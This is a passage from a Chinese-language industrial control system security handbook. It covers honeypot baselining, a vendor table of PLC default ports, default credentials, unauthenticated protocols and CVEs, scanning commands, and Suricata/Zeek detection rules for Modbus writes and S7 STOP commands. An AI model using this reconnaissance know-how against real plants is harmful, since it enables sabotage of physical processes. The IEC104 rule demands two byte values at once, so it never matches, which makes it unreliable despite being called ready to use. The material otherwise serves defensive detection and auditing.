ls /usr/lib/python3/dist-packages/conpot/templates/            # modbus / s7comm / enip / iec104 / snmp / ipmi
docker run -p 502:5020 -p 102:10201 -it honeynet/conpot:latest
```
对着蜜罐把 2.1-2.7 的脚本全跑一遍，把读写字节流存成基线；进现场后比对响应差异（真设备的异常码、超时、连接数限制都不一样）。

## 六、厂商专项速查
| 厂商 | 默认端口 | 默认凭据 | 专有协议 | 已知高危 CVE |
|---|---|---|---|---|
| 西门子 S7-300/400/1200/1500 | 102/tcp、161/udp、80 | S7 通信无认证；Web 管理 `admin`（现场改过） | S7comm / S7comm-plus（1200/1500 加密） | CVE-2020-15782（S7-1500 内存保护绕过）、CVE-2019-10929（1200/1500 通信栈） |
| 西门子 WinCC / TIA | 135/445、1433、8080 | Windows 域账号 | WinCC 私有 OPC（DCOM） | 工程文件解析类（CVE-2019-10916 一族）；Log4Shell 影响其 Java Web 组件 |
| 施耐德 Modicon M340/M580/Quantum | 502/tcp、80、21/ftp | FTP/Telnet 出厂口令（M340 现场常留） | Modbus、Umas（0x5a/0x6b 无认证读写） | Umas 无认证读写属协议设计问题，编号按施耐德安全公告核 |
| 罗克韦尔 ControlLogix/CompactLogix | 44818/tcp、2222/tcp、80 | CIP 无认证；FactoryTalk 用 Windows 账号 | EtherNet/IP + CIP | CVE-2021-22681（Logix 密钥恢复 → 可建 CIP 连接） |
| ABB AC500 / 800xA | 502、80、443、102 | Web 管理出厂口令 | Modbus、PROFIBUS/PROFINET、800xA 私有 | AC500 Web 组件与 800xA 历史漏洞按 ABB 公告核 |
| GE iFIX / Proficy / RX3i | 135/445、1433、80 | Windows 账号 + SQL `sa` | SRTP（RX3i，18245/udp）、iFIX OPC | Proficy Historian 多年 SQL 注入类问题 |
| 三菱 MELSEC iQ-R/Q/L/F | 5007/udp（SLMP）、5006、80 | SLMP 无认证 | MELSEC / SLMP / CC-Link IE | CVE-2019-13558（MELSEC 拒绝服务） |
| VxWorks 系 RTU/保护装置 | 视固件 | — | 各家私有 | CVE-2019-12255（URGENT/11，IPnet 栈） |
版本边界现场核（表里的编号是入口，不是结论）：
```bash
nmap -sV -p102,502,44818,80 --script vulners 10.0.0.30      # 需 vulners.nse + API key
searchsploit --id siemens s7 ; searchsploit --id schneider modbus ; searchsploit --id rockwell factorytalk
grep -iE 'siemens|schneider|rockwell' ~/.dsh/tgsec-kb/INDEX.md
```

## 七、检测与审计（OT 侧日志）
### 7.1 日志源与关键字段
| 源 | 位置 | 关键字段 |
|---|---|---|
| OT 防火墙 | 会话日志（syslog → SIEM） | `src/dst`、`dst_port`、`action=deny`、跨区（L2→L3、L3→L3.5） |
| Zeek | `modbus.log / dnp3.log / s7comm.log / enip.log` | `func`（写类功能码）、`unit_id`、`exception` |
| Suricata | `eve.json` | `alert.signature`、`payload_printable` |
| PLC 诊断缓冲区 | TIA/RSLogix 在线读取 | 连接资源耗尽、非法功能码、STOP 事件 |
| Windows 事件 | HMI/工程站 4624/4625/4672/4688 | 非工作时间的登录、异常进程 |
| Historian | 写入审计表 | 点值跳变、非计划改配方 |
### 7.2 三条检测规则（Suricata，直接可用）
```yaml
# 1) Modbus 写多个寄存器（FC16）——白名单外的源一律告警
alert tcp ![$MODBUS_MASTERS] any -> $OT_SUBNET 502 (msg:"OT Modbus FC16 write multiple registers"; \
  flow:to_server,established; dsize:>10; byte_test:1,=,16,7; \
  threshold:type limit,track by_src,count 5,seconds 60; sid:1000016; rev:1;)
# 2) S7 停机（功能码 0x29）
alert tcp ![$ENG_STATIONS] any -> $OT_SUBNET 102 (msg:"OT S7 PLC STOP command"; \
  flow:to_server,established; byte_test:1,=,0x29,17; classtype:attempted-dos; sid:1000102; rev:1;)
# 3) IEC104 遥控类 ASDU（45/46 单点/双点命令）
alert tcp any any -> $OT_SUBNET 2404 (msg:"OT IEC104 control command"; \
  flow:to_server,established; byte_test:1,=,45,6; byte_test:1,=,46,6; sid:1000240; rev:1;)
```
Zeek 侧同一件事（Elastic/Splunk 口径）：
```
event.dataset : "zeek.modbus" and modbus.func : ("WRITE_COILS" or "WRITE_SINGLE_REGISTER" or "WRITE_MULTIPLE_COILS" or "WRITE_MULTIPLE_REGISTERS") and not source.ip : ("10.0.0.60" or "10.0.0.61")
```
### 7.3 基线先立，告警才有意义
1. 只允许固定的两台工程站/SCADA 服务器向 PLC 发写类功能码，其余源 deny（防火墙 + 7.2 规则双保险）。
2. PROFINET 只允许 IO 控制器与 IO 设备之间通信，禁止跨 L2 段的 DCP/RT 帧。
3. 每条写命令都要能追到人：工程站开进程审计（4688 + 命令行），远控软件连接日志集中采集。
4. Zeek 原始日志与 pcap 一起归档，pcap 至少 7 天滚动；审计留存按现场要求落库（多数工控现场 ≥ 6 个月）。
### 7.4 异常写入后的复核顺序
```bash
cat modbus.log | zeek-cut ts id.orig_h func | grep -Ei 'WRITE' | tail -50                  # 1. 定位写源
tcpdump -r ot.pcap -nn -A 'host 10.0.0.66 and tcp port 502' | grep -B2 -A2 '05 00\|06 00\|10 00'   # 2. 原始 PDU
python3 -c "from pymodbus.client import ModbusTcpClient as C; c=C('10.0.0.10'); c.connect(); print(c.read_holding_registers(0,16,slave=1).registers)"  # 3. 读回比对
# 4. TIA/RSLogix 在线读设备诊断缓冲区，确认有无 STOP / 连接资源耗尽事件
```
